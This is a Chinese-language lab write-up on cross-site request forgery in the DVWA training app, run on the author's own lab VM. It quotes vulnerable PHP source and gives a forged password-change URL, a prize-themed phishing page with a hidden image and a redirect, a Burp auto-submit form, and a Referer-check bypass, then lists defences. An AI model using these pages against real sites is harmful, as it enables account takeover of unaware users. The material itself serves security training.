# DVWA CSRF 从漏洞验证到钓鱼页面构造

## 1. 基本信息
**CSRF（Cross-Site Request Forgery，跨站请求伪造）**。
这个模块和前两个有个本质区别：**Brute Force 和 Command Injection 是"我直接打服务器"，而 CSRF 是"我骗受害者自己去打服务器"**。攻击者全程不接触目标系统的凭据，只是借用受害者的登录态。理解这一点，你就抓住了 CSRF 的灵魂。
CSRF的本质：借用受害者的 Cookie
> 合规提醒：以下全部在你自己的 CentOS DVWA 靶机内操作。

## 2. 漏洞概述
DVWA 这一关的功能是**修改密码**：登录后输入新密码 → 提交 → 密码被改。
正常流程是用户在 DVWA 页面里操作。
但是CSRF 攻击的场景是：
> 受害者已经登录了 DVWA（浏览器里有有效 session cookie）→ 受害者访问了攻击者构造的恶意页面 → 恶意页面里藏了一个"向 DVWA 提交改密码"的请求 → 浏览器**自动带上 DVWA 的 cookie** 发出这个请求 → 服务端看到 cookie 有效，就执行了 → 密码被改，受害者不知情。

浏览器有一个"贴心"的设计：**访问某个域名时，会自动带上该域名下所有有效的 Cookie**。这个设计本意是保持登录状态，但它带来了副作用——
> 只要用户在 DVWA 里登录着，那么**任何页面**（哪怕是 evil.com）只要向 DVWA 发起请求，浏览器都会自动附上 `PHPSESSID`。服务器看到合法 Cookie，就认为是用户本人操作。

### 2.1 CSRF 成立的三个必要条件

| 条件                 | 说明             | DVWA Low 是否满足 |
| ------------------ | -------------- | ------------- |
| ① 有敏感操作            | 改密码、转账、加管理员    | ✅ 改密码         |
| ② 会话基于 Cookie 自动携带 | 服务端靠 Cookie 认人 | ✅ PHPSESSID   |
| ③ 请求参数可预测          | 没有随机 Token 保护  | ✅ 只有新旧密码      |

三个条件同时成立，CSRF 就成立。**防御的核心就是破坏第③条——加不可预测的 Token。**

### 2.2 CSRF 与 XSS 的区别
| **<br><br>维度<br><br>** | **<br><br>CSRF<br><br>** | **<br><br>XSS<br><br>**     |
| ---------------------- | ------------------------ | --------------------------- |
| 攻击目标                   | 冒用用户身份执行操作               | 窃取/操作用户数据                   |
| 是否需要用户交互               | **必须**（诱导点击/访问）          | 不一定（存储型无需）                  |
| 是否依赖 Cookie            | **核心依赖**​                | 常用 Cookie 偷 session         |
| 攻击者能否看到响应              | **看不到**（盲打）              | 能（脚本在自己控制下）                 |
| 典型 payload             | `<img src="改密码URL">`     | `<script>alert(1)</script>` |

一句话记：**XSS 是"我在你页面里执行代码"，CSRF 是"我让你的浏览器替我发请求"。**



## 3. 环境准备
- 靶机 IP：`192.168.73.135`
- DVWA 访问地址：`http://192.168.73.135/DVWA`
- DVWA Security 设为 `Low`
- 浏览器代理指向 Burp：`127.0.0.1:8080`
- URL：`http://192.168.73.135/DVWA/vulnerabilities/csrf/`
- 登录状态：已登录 DVWA，security level=low

## 4. 复现步骤
### 4.0 Low：先正常改密码流程
1. 浏览器登录 DVWA，Security 设 **Low**，进入 **CSRF**​ 模块
2. 页面有两个输入框：New password / Confirm new password，点 Change。观察请求：
3. 页面显示 `Password Changed.`
4. URL地址栏明文显示
```text
http://192.168.73.135/DVWA/vulnerabilities/csrf/?password_new=1111&password_conf=1111&Change=Change#
```
**是 GET 请求，参数全在 URL 里，没有任何 token**。这意味着——**一个 URL 就能改密码**。

### 4.1 Low：源码分析 + 地址栏验证
DVWA Low 源码分析
`vulnerabilities/csrf/source/low.php` 核心逻辑：
```php
if( isset( $_GET[ 'Change' ] ) ) {
    $pass_new  = $_GET[ 'password_new' ];
    $pass_conf = $_GET[ 'password_conf' ];

    if( $pass_new == $pass_conf ) {
        $pass_new = mysqli_real_escape_string($GLOBALS["___mysqli_ston"], $pass_new);
        $insert = "UPDATE `users` SET password = '$pass_new' WHERE user = '" . dvwaCurrentUser() . "';";
        $result = mysqli_query($GLOBALS["___mysqli_ston"], $insert);
        ...
    }
}
```
三个致命点：
1. **`$_GET`**​ —— 改密码这种高危操作竟然用 GET，意味着**一个 URL 就能完成，可以被 `<img>`、`<iframe>`、超链接、甚至聊天软件预览直接触发。
2. **无 Token**​ —— 没有任何随机校验值。
3. **无当前密码验证**​ —— 不需要知道原密码。

所以最终的攻击 URL 就是：
```
http://192.168.73.135/DVWA/vulnerabilities/csrf/?password_new=hacked&password_conf=hacked&Change=Change
```
**任何人只要让已登录的受害者访问这个 URL，密码就被改了。**

地址栏直接访问（最直接的“攻击”）
```text
http://192.168.73.135/DVWA/vulnerabilities/csrf/?password_new=hacked&password_conf=hacked&Change=Change#
```
1. 伪造修改密码的URL链接，**在同一浏览器的地址栏**里直接粘贴回车
2. 让受害者访问上面的伪造URL
3. 页面显示 `Password Changed.` —— 漏洞确认，密码被改
如果受害者此时已登录 DVWA，浏览器会自动带上 `PHPSESSID` cookie，服务端执行改密码 → 密码变成 `hacked`。攻击者不知道原密码，但知道新密码，直接登录即可。

> 这就是 CSRF 的最小化形式。不需要任何脚本，一个超链接就行。受害者点一下链接，密码就没了。

新版本DVWA csrf页面有Test Credentials功能
输入账号：admin，原密码：password和1111，都显示密码错误`Wrong password for 'admin'`
	说明，密码已经被修改，漏洞存在。


### 4.2 Low：构造恶意 HTML 页面（含 SameSite 影响分析）
新建一个 `evil.html`，放到**另一个端口/另一台机器**上（模拟攻击者网站）：
我是放在了kali上，进入网站目录，然后启动
```bash
python -m http.server 8000
```

```html
<!DOCTYPE html>
<html>
<head><meta charset="utf-8"><title>恭喜您中奖了！</title></head>
<body>
  <h2>正在领取奖品，请稍候...</h2>
  <!-- 方式 A：img 标签（老式写法） -->
  <img src="http://192.168.73.135/DVWA/vulnerabilities/csrf/?password_new=hacked&password_conf=hacked&Change=Change" style="display:none">

  <!-- 方式 B：JS 顶级跳转（现代浏览器更可靠） -->
  <script>
    location.href = "http://192.168.73.135/DVWA/vulnerabilities/csrf/?password_new=hacked&password_conf=hacked&Change=Change";
  </script>
</body>
</html>
```

然后用**另一个浏览器**（或同一浏览器的隐身窗口不行，因为没登录态）——正确做法是：**用受害者身份的浏览器（已登录 DVWA）去访问这个恶意页面**，iframe 静默加载那个 URL → 请求发出 → 密码被改。**用户只看到"中奖"页面，毫无察觉**。
然后回到 DVWA 刷新，发现密码已被改。

`<img>` 的 `src` 加载时会发 GET 请求，浏览器自动带 cookie。**这是 CSRF 里最常用的"隐蔽触发"标签**——不需要 iframe，不需要 JS。

##### ⚠️ 这里有个现代浏览器的坑
Chrome/Firefox 现在默认 **`SameSite=Lax`**，意思是：

| 请求类型                                  | 是否携带 Cookie |
| ------------------------------------- | ----------- |
| 顶级导航（点链接、`location.href`、表单提交）        | ✅ 携带        |
| 子资源（`<img>`、`<iframe>`、`<script>` 加载） | ❌ **不携带**​  |

所以**方式 A 的 `<img>` 在现代浏览器里大概率失效**（请求发出去了但不带 Cookie，服务器认为未登录），而**方式 B 的 JS 跳转属于顶级导航，能带上 Cookie**。

### 4.3 Burp 复现（Generate CSRF PoC，一键生成）
Burp 有个专门的功能，能直接把抓到的请求转成 CSRF PoC 页面：
1. 在 DVWA CSRF 页面正常改一次密码，Burp 抓到 `GET /DVWA/vulnerabilities/csrf/?password_new=...&password_conf=...&Change=Change`
2. 右键 → **Engagement tools(专业版可以用，社区版不支持) → Generate CSRF PoC**
3. 弹窗里可以勾选 **Include auto-submit script**（自动提交脚本）
4. 点 **Copy HTML**​ 或 **Test in browser**，Burp 会生成一个完整的恶意 HTML

生成的 HTML 大概是：

```html
<html>
  <body>
    <form action="http://192.168.73.135/DVWA/vulnerabilities/csrf/" method="GET">
      <input type="hidden" name="password_new" value="hacked" />
      <input type="hidden" name="password_conf" value="hacked" />
      <input type="hidden" name="Change" value="Change" />
      <input type="submit" value="Submit request" />
    </form>
    <script>document.forms[0].submit();</script>
  </body>
</html>
```
**这个功能的价值**：它自动帮你处理了表单构造、编码、自动提交，省去手写 HTML 的功夫。

### 4.4 Python 脚本：验证 + PoC 生成器
#### 脚本 1：漏洞验证（确认可打）[verify_csrf.py](csrf/dvwa-low/verity_csrf.py)
#### 脚本 2：PoC 生成器 [generate_poc.py](csrf/dvwa-low/generate_poc.py)


### 4.5 Medium：Referer 检查与"文件名包含"绕过
切 **Medium**，重新打开页面。发现直接访问改密码 URL 不生效了，报错类似 `That request didn't look correct.`。
源码关键：
```php
if( stripos( $_SERVER[ 'HTTP_REFERER' ] ,$_SERVER[ 'SERVER_NAME' ]) !== false ) {
    // 允许改密码
}
```
逻辑是：**Referer 里必须包含服务器名**（`192.168.73.135`）。

**绕过思路（经典）**：子串匹配的缺陷
`stripos` 是"包含"判断，不是"等于"。所以只要让自己的页面路径里带上目标 IP 就行：
```
方式一：改文件名
攻击者服务器上放一个文件，命名为：192.168.73.135.html
受害者访问：http://attacker.com/192.168.73.135.html
此时 Referer = http://attacker.com/192.168.73.135.html
→ 包含 "192.168.73.135" → 检查通过！

方式二：建个目录，把网页文件放进去
在攻击者机器（或虚拟机自己另一个端口）上
mkdir -p /var/www/html/192.168.73.135    # 目录名就是目标IP
cp evil.html /var/www/html/192.168.73.135/
# 受害者访问 http://attacker-ip/192.168.73.135/evil.html
```

另一种绕过：同域页面（还没有学到，回头再来试下）
如果能在目标站点上写一个页面（通过前面的 **File Upload** 传个 html，或 **File Inclusion** 包含），从目标域页面发起请求，Referer 天然是目标主机名，直接过。

#### Burp 验证
用 Burp 拦截改密码请求，发送到 Repeater。
先发一次"不带 Referer"的（看失败）：删掉请求里所有 `Referer:` 开头的行，点send，看右边响应 → 看到 `That request didn't look correct.`
手动加 Referer，再发（看成功）： `Referer: http://192.168.73.135/anything` → 发送send → 成功。右边响应变成 `Password Changed.` → **密码改成功了！**
证明检查逻辑脆弱：**只查字符串包含，不查真实来源**。


### 4.6 等级对比 & 防御本质

|     | Low                   | Medium                |
| --- | --------------------- | --------------------- |
| 防护  | 无                     | Referer 检查（子串匹配）      |
| 绕过  | 一个 URL /`<img>` /自动表单 | 路径塞目标 IP 绕过子串匹配；或同域页面 |

## 5. 危害说明（账号接管 → 越权 → 业务损失）
- 账号被接管：修改密码或转账等
- 财产损失：强制发起转账，购买商品等
- 敏感信息泄露：私密内容被公开等

## 6. 修复建议
- 加入Token
- **"要求输入当前密码"是 CSRF 的终极解药**——因为攻击者不知道原密码，无法构造合法请求。
- **SameSite Cookie**（`SameSite=Strict/Lax`）——浏览器**不跨站发送** cookie，CSRF 根本发不出有效请求
>**SameSite cookie 是现代 CSRF 防御的基石**：`Set-Cookie: PHPSESSID=xxx; SameSite=Strict`。
>默认大部分浏览器SameSite是Lax，顶级导航（点链接、`location.href`、表单提交）携带cookie，子资源（`<img>`、`<iframe>`、`<script>` 加载）不携带cookie。
>浏览器对**跨站请求**不发送这个 cookie，CSRF 攻击发出去的请求是"无 cookie 的裸请求"，服务端直接当未登录处理。
>DVWA 是老应用，没设 SameSite，所以能打。


## 7. 复盘与坑
- 坑 1：开始不理解csrf，以为只是改密码。后面了解清楚是跨站在不知情的情况下修改了密码
    
- 坑 2：Medium难度（绕过referrer）时，报错That request didn't look correct.失败的关键原因是：**现代浏览器默认的 Referrer-Policy 把跨站 Referer 的路径截掉了**。
    
- 学到：meta标签元数据容器内容，referrer-policy，SameSite cookie以及浏览器的兜底安全策略。






